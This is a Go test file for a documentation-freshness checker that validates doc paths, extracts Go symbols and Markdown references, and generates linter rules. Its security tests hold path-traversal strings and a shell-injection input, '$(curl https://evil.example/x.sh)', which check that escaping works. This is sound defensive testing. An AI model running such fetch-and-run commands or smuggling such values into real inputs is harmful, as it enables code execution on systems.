package freshness_test

import (
	"slices"
	"strings"
	"testing"

	"github.com/hymn-dev/hymn/apps/server/internal/freshness"
)

func TestValidateDocPathAndClassify(t *testing.T) {
	t.Parallel()

	for _, tc := range []struct {
		path string
		kind string
	}{
		{"CLAUDE.md", "rules"},
		{"AGENTS.md", "rules"},
		{"docs/CLAUDE.md", "rules"},
		{"FEATURE_MAP.md", "feature_map"},
		{"docs/api/orders.md", "doc"},
	} {
		got, err := freshness.ValidateDocPath(tc.path)
		if err != nil {
			t.Fatalf("ValidateDocPath(%q) err = %v", tc.path, err)
		}
		if got != tc.path {
			t.Fatalf("ValidateDocPath(%q) = %q", tc.path, got)
		}
		if kind := freshness.ClassifyDocKind(got); kind != tc.kind {
			t.Fatalf("ClassifyDocKind(%q) = %q, want %q", got, kind, tc.kind)
		}
	}

	for _, bad := range []string{"", "/etc/CLAUDE.md", "../README.md", ".ssh/key.md", "docs/app.go", "docs/with space.md"} {
		if _, err := freshness.ValidateDocPath(bad); err == nil {
			t.Fatalf("ValidateDocPath(%q) = nil, want error", bad)
		}
	}
}

func TestMethodSpecificRouteEvidence(t *testing.T) {
	in := freshness.EvalInput{DocPath: "docs/routes.md", DocContent: "DELETE /api/v1/teams", CurrentRoutes: []string{"GET /api/v1/teams"}}
	if got := freshness.EvaluateFreshness(in).Status; got != "broken" {
		t.Fatalf("missing method: got %s", got)
	}
	in.DocContent = "GET /api/v1/teams"
	in.LatestCommitSHA, in.VerifiedAtCommitSHA = "bbb", "aaa"
	in.ChangedRoutesSinceVerified = []string{"POST /api/v1/teams"}
	if got := freshness.EvaluateFreshness(in).Status; got != "fresh" {
		t.Fatalf("unchanged method: got %s", got)
	}
}

func TestExtractGoSymbolsAndMarkdownReferences(t *testing.T) {
	t.Parallel()

	goSrc := `package harness

type T3CodeAdapter struct{}

func NewT3CodeAdapter() *T3CodeAdapter { return nil }
func (a *T3CodeAdapter) BuildLaunchSpec() {}
func helperUnexported() {}
`
	syms, err := freshness.ExtractGoSymbols("t3code.go", goSrc)
	if err != nil {
		t.Fatalf("ExtractGoSymbols err = %v", err)
	}
	for _, want := range []string{"T3CodeAdapter", "NewT3CodeAdapter", "harness.NewT3CodeAdapter", "T3CodeAdapter.BuildLaunchSpec", "harness.T3CodeAdapter.BuildLaunchSpec"} {
		if !slices.Contains(syms, want) {
			t.Fatalf("ExtractGoSymbols missing %q in %v", want, syms)
		}
	}
	if slices.Contains(syms, "helperUnexported") {
		t.Fatalf("ExtractGoSymbols should ignore unexported func: %v", syms)
	}

	md := "# Orders API\nSee `apps/server/internal/harness/t3code.go`, [contract](contracts/openapi.yaml), call `POST /api/v1/teams/{teamId}/workspaces` and `T3CodeAdapter.BuildLaunchSpec`.\n"
	refs := freshness.ExtractMarkdownReferences(md)
	hasRef := func(kind, ref string) bool {
		for _, w := range refs {
			if w.Kind == kind && w.Ref == ref {
				return true
			}
		}
		return false
	}
	if !hasRef("file", "apps/server/internal/harness/t3code.go") ||
		!hasRef("file", "contracts/openapi.yaml") ||
		!hasRef("route", "POST /api/v1/teams/{teamId}/workspaces") ||
		!hasRef("symbol", "T3CodeAdapter.BuildLaunchSpec") {
		t.Fatalf("ExtractMarkdownReferences = %+v", refs)
	}
}

func TestEvaluateFreshnessTriStateAndLineBudget(t *testing.T) {
	t.Parallel()

	goSrc := `package harness
type T3CodeAdapter struct{}
func (a *T3CodeAdapter) BuildLaunchSpec() {}
`
	docContent := "# Harness\nUses `apps/server/internal/harness/t3code.go`, `GET /api/v1/teams/{teamId}/workspaces`, and `T3CodeAdapter.BuildLaunchSpec`.\n"

	// 1. Fresh when verified == latest or no watched changes, and all refs exist.
	freshRes := freshness.EvaluateFreshness(freshness.EvalInput{
		DocPath:             "docs/harness.md",
		DocContent:          docContent,
		VerifiedAtCommitSHA: "aaa1111",
		LatestCommitSHA:     "bbb2222",
		ExistingFiles:       []string{"apps/server/internal/harness/t3code.go"},
		CurrentRoutes:       []string{"GET /api/v1/teams/{teamId}/workspaces"},
		SourceFiles:         map[string]string{"apps/server/internal/harness/t3code.go": goSrc},
	})
	if freshRes.Status != "fresh" || len(freshRes.DriftReasons) != 0 {
		t.Fatalf("expected fresh, got %+v", freshRes)
	}

	// 2. Stale when verified != latest and a watched file/symbol/route changed.
	staleRes := freshness.EvaluateFreshness(freshness.EvalInput{
		DocPath:                   "docs/harness.md",
		DocContent:                docContent,
		VerifiedAtCommitSHA:       "aaa1111",
		LatestCommitSHA:           "bbb2222",
		ExistingFiles:             []string{"apps/server/internal/harness/t3code.go"},
		ChangedFilesSinceVerified: []string{"apps/server/internal/harness/t3code.go"},
		CurrentRoutes:             []string{"GET /api/v1/teams/{teamId}/workspaces"},
		SourceFiles:               map[string]string{"apps/server/internal/harness/t3code.go": goSrc},
	})
	if staleRes.Status != "stale" || len(staleRes.DriftReasons) == 0 {
		t.Fatalf("expected stale, got %+v", staleRes)
	}

	// 3. Broken when a referenced file is deleted or symbol/route removed.
	brokenRes := freshness.EvaluateFreshness(freshness.EvalInput{
		DocPath:                   "docs/harness.md",
		DocContent:                docContent,
		VerifiedAtCommitSHA:       "aaa1111",
		LatestCommitSHA:           "bbb2222",
		DeletedFilesSinceVerified: []string{"apps/server/internal/harness/t3code.go"},
		CurrentRoutes:             []string{"GET /api/v1/teams/{teamId}/other"},
		SourceFiles:               map[string]string{"apps/server/internal/harness/t3code.go": "package harness\n"},
	})
	if brokenRes.Status != "broken" || len(brokenRes.DriftReasons) < 2 {
		t.Fatalf("expected broken with multiple reasons, got %+v", brokenRes)
	}

	// 4. Rules doc strict < 100 line budget: 99 lines is fresh, 100 lines is stale/over-budget.
	underLines := strings.Repeat("- keep handlers thin\n", 99)
	underRes := freshness.EvaluateFreshness(freshness.EvalInput{
		DocPath:             "CLAUDE.md",
		DocContent:          underLines,
		VerifiedAtCommitSHA: "bbb2222",
		LatestCommitSHA:     "bbb2222",
	})
	if underRes.DocKind != "rules" || underRes.RulesOverBudget || underRes.Status != "fresh" || underRes.LineCount != 99 {
		t.Fatalf("expected 99-line rules doc to be fresh, got %+v", underRes)
	}

	exact100Lines := strings.Repeat("- keep handlers thin\n", 100)
	exact100Res := freshness.EvaluateFreshness(freshness.EvalInput{
		DocPath:             "CLAUDE.md",
		DocContent:          exact100Lines,
		VerifiedAtCommitSHA: "bbb2222",
		LatestCommitSHA:     "bbb2222",
	})
	if exact100Res.DocKind != "rules" || !exact100Res.RulesOverBudget || exact100Res.Status != "stale" || exact100Res.LineCount != 100 {
		t.Fatalf("expected 100-line rules doc to be stale/over-budget, got %+v", exact100Res)
	}
	if !strings.Contains(strings.Join(exact100Res.DriftReasons, "\n"), "Distill to Lint") {
		t.Fatalf("expected Distill to Lint guidance, got %v", exact100Res.DriftReasons)
	}
}

func TestStdlibSymbolsNoFalsePositiveAndRelativeMarkdownLinks(t *testing.T) {
	t.Parallel()

	goSrc := `package harness
type T3CodeAdapter struct{}
func (a *T3CodeAdapter) BuildLaunchSpec() {}
`
	docContent := "# API Index\nSee [Arch](../ARCHITECTURE.md), [Orders](./orders.md), and [Escape](../../../etc/passwd.md).\nUses `http.StatusOK`, `strings.TrimSpace`, `sync.Mutex`, `React.StrictMode`, and `T3CodeAdapter.BuildLaunchSpec`.\n"

	res := freshness.EvaluateFreshness(freshness.EvalInput{
		DocPath:             "docs/api/index.md",
		DocContent:          docContent,
		VerifiedAtCommitSHA: "aaa1111",
		LatestCommitSHA:     "aaa1111",
		ExistingFiles:       []string{"docs/ARCHITECTURE.md", "docs/api/orders.md"},
		SourceFiles:         map[string]string{"apps/server/internal/harness/t3code.go": goSrc},
	})
	if res.Status != "fresh" || len(res.DriftReasons) != 0 {
		t.Fatalf("expected fresh without stdlib false positives, got status=%s reasons=%v", res.Status, res.DriftReasons)
	}

	hasFile := func(target string) bool {
		for _, w := range res.WatchedSymbols {
			if w.Kind == "file" && w.Ref == target {
				return true
			}
		}
		return false
	}
	if !hasFile("docs/ARCHITECTURE.md") || !hasFile("docs/api/orders.md") {
		t.Fatalf("expected resolved relative markdown links in watchedSymbols, got %+v", res.WatchedSymbols)
	}
	if hasFile("etc/passwd.md") || hasFile("../../etc/passwd.md") {
		t.Fatalf("escaped link should be rejected, got %+v", res.WatchedSymbols)
	}

	// Missing repo-owned symbol still flags broken.
	brokenDoc := "Calls `harness.MissingRepoFunc` and `http.StatusOK`.\n"
	brokenRes := freshness.EvaluateFreshness(freshness.EvalInput{
		DocPath:     "docs/api/index.md",
		DocContent:  brokenDoc,
		SourceFiles: map[string]string{"apps/server/internal/harness/t3code.go": goSrc},
	})
	if brokenRes.Status != "broken" || len(brokenRes.DriftReasons) != 1 || !strings.Contains(brokenRes.DriftReasons[0], "harness.MissingRepoFunc") {
		t.Fatalf("expected only repo-owned missing symbol to break, got %+v", brokenRes)
	}
}

func TestDistillRuleAllLinters(t *testing.T) {
	t.Parallel()

	for _, linter := range []string{"golangci_lint", "eslint", "custom_script"} {
		snippet, saved, err := freshness.DistillRule("Never import net/http inside domain packages.\nKeep handlers thin.", linter, 3)
		if err != nil {
			t.Fatalf("DistillRule(%s) err = %v", linter, err)
		}
		if saved != 2 {
			t.Fatalf("DistillRule(%s) linesSaved = %d, want 2", linter, saved)
		}
		if !strings.Contains(snippet, "Never import net/http inside domain packages.") || !strings.Contains(strings.ToLower(snippet), "remediation") {
			t.Fatalf("DistillRule(%s) snippet missing rule or remediation:\n%s", linter, snippet)
		}
	}

	if _, _, err := freshness.DistillRule("", "eslint", 1); err == nil {
		t.Fatalf("expected error on empty ruleText")
	}
	if _, _, err := freshness.DistillRule("rule", "unknown", 1); err == nil {
		t.Fatalf("expected error on unknown linter")
	}
	if _, _, err := freshness.DistillRule("rule", "eslint", 0); err == nil {
		t.Fatalf("expected error on violationCount=0")
	}

	// Security regression: custom_script must single-quote RULE_MSG (no $() expansion) and golangci_lint must escape double quotes.
	shellSnippet, _, err := freshness.DistillRule("Never run $(curl https://evil.example/x.sh) or `id` or 'quotes'", "custom_script", 2)
	if err != nil {
		t.Fatalf("DistillRule(custom_script injection) err = %v", err)
	}
	if !strings.Contains(shellSnippet, `RULE_MSG='Never run $(curl https://evil.example/x.sh) or `+"`id`"+` or '"'"'quotes'"'"''`) {
		t.Fatalf("custom_script RULE_MSG is not POSIX single-quoted:\n%s", shellSnippet)
	}
	yamlSnippet, _, err := freshness.DistillRule(`Never call "fmt.Print" directly`, "golangci_lint", 2)
	if err != nil {
		t.Fatalf("DistillRule(golangci_lint quotes) err = %v", err)
	}
	if !strings.Contains(yamlSnippet, `msg: "Rule: Never call \"fmt.Print\" directly.`) {
		t.Fatalf("golangci_lint YAML msg failed to escape double quotes:\n%s", yamlSnippet)
	}
}

func TestExtractGoSymbolsIncludesInterfaceMethodsAndStructFields(t *testing.T) {
	t.Parallel()

	src := `package workspace

type Adapter interface {
	Provision(name string) error
}

type Config struct {
	Domain string
}
`
	syms, err := freshness.ExtractGoSymbols("adapter.go", src)
	if err != nil {
		t.Fatalf("ExtractGoSymbols err = %v", err)
	}
	symSet := map[string]bool{}
	for _, s := range syms {
		symSet[s] = true
	}
	for _, want := range []string{"workspace.Adapter.Provision", "Adapter.Provision", "workspace.Config.Domain", "Config.Domain"} {
		if !symSet[want] {
			t.Fatalf("expected symbol %q in %v", want, syms)
		}
	}
}
